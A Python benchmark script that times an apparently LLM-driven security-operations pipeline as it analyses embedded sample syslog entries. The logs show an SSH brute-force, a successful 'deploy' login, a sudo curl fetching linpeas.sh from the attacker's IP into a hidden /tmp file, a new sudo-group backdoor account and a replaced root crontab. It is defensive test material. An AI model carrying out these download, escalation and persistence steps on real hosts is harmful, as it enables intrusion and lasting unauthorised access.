import os
import time
from soc_engine import run_soc_crew

CHUNKY_LOGS = """
Dec 13 02:58:10 prod-web-01 CRON[11402]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)
Dec 13 02:58:12 prod-web-01 CRON[11402]: pam_unix(cron:session): session closed for user root
Dec 13 03:01:14 prod-web-01 sshd[11450]: Invalid user admin from 185.220.101.4 port 54112
Dec 13 03:01:15 prod-web-01 sshd[11450]: Failed password for invalid user admin from 185.220.101.4 port 54112 ssh2
Dec 13 03:01:16 prod-web-01 sshd[11452]: Invalid user ubnt from 185.220.101.4 port 54118
Dec 13 03:01:17 prod-web-01 sshd[11452]: Failed password for invalid user ubnt from 185.220.101.4 port 54118 ssh2
Dec 13 03:01:19 prod-web-01 sshd[11455]: Failed password for root from 185.220.101.4 port 54124 ssh2
Dec 13 03:01:20 prod-web-01 sshd[11455]: Failed password for root from 185.220.101.4 port 54124 ssh2
Dec 13 03:01:22 prod-web-01 sshd[11458]: Failed password for root from 185.220.101.4 port 54130 ssh2
Dec 13 03:01:24 prod-web-01 sshd[11461]: Failed password for deploy from 185.220.101.4 port 54136 ssh2
Dec 13 03:01:26 prod-web-01 sshd[11464]: Failed password for deploy from 185.220.101.4 port 54140 ssh2
Dec 13 03:01:28 prod-web-01 sshd[11464]: Accepted password for deploy from 185.220.101.4 port 54140 ssh2
Dec 13 03:01:28 prod-web-01 sshd[11464]: pam_unix(sshd:session): session opened for user deploy(uid=1002) by (uid=0)
Dec 13 03:01:30 prod-web-01 sshd[11464]: Received disconnect from 185.220.101.4 port 54140:11: disconnected by user
Dec 13 03:01:30 prod-web-01 sshd[11464]: pam_unix(sshd:session): session closed for user deploy
Dec 13 03:03:05 prod-web-01 systemd[1]: Starting Daily apt download activities...
Dec 13 03:03:09 prod-web-01 systemd[1]: apt-daily.service: Deactivated successfully.
Dec 13 03:04:11 prod-web-01 sshd[11510]: Accepted password for deploy from 185.220.101.4 port 55012 ssh2
Dec 13 03:04:11 prod-web-01 sshd[11510]: pam_unix(sshd:session): session opened for user deploy(uid=1002) by (uid=0)
Dec 13 03:04:45 prod-web-01 sudo:   deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/curl -fsSL http://185.220.101.4:8080/linpeas.sh -o /tmp/.cache_chk.sh
Dec 13 03:04:52 prod-web-01 sudo:   deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/chmod +x /tmp/.cache_chk.sh
Dec 13 03:05:18 prod-web-01 sudo:   deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/sbin/useradd -m -s /bin/bash -G sudo svc_backup
Dec 13 03:05:18 prod-web-01 useradd[11542]: new group: name=svc_backup, GID=1005
Dec 13 03:05:18 prod-web-01 useradd[11542]: new user: name=svc_backup, UID=1005, GID=1005, home=/home/svc_backup, shell=/bin/bash
Dec 13 03:05:25 prod-web-01 passwd[11546]: pam_unix(passwd:chauthtok): password changed for svc_backup
Dec 13 03:06:02 prod-web-01 sudo:   deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/crontab -l
Dec 13 03:06:15 prod-web-01 crontab[11552]: (root) REPLACE (root)
Dec 13 03:07:40 prod-web-01 sshd[11510]: pam_unix(sshd:session): session closed for user deploy
Dec 13 03:10:00 prod-web-01 CRON[11601]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)
Dec 13 03:10:01 prod-web-01 CRON[11601]: pam_unix(cron:session): session closed for user root
"""

if __name__ == "__main__":
    manager = os.getenv("TIER2_MANAGER_MODEL", "ollama/gemma4:26b")
    print(f"\n>>> Benchmarking Manager: {manager} <<<")
    start = time.perf_counter()
    report = run_soc_crew(CHUNKY_LOGS)
    elapsed = time.perf_counter() - start
    print(f"\n=== COMPLETED IN {elapsed:.2f} SECONDS ===")
    print(report.model_dump_json(indent=2))
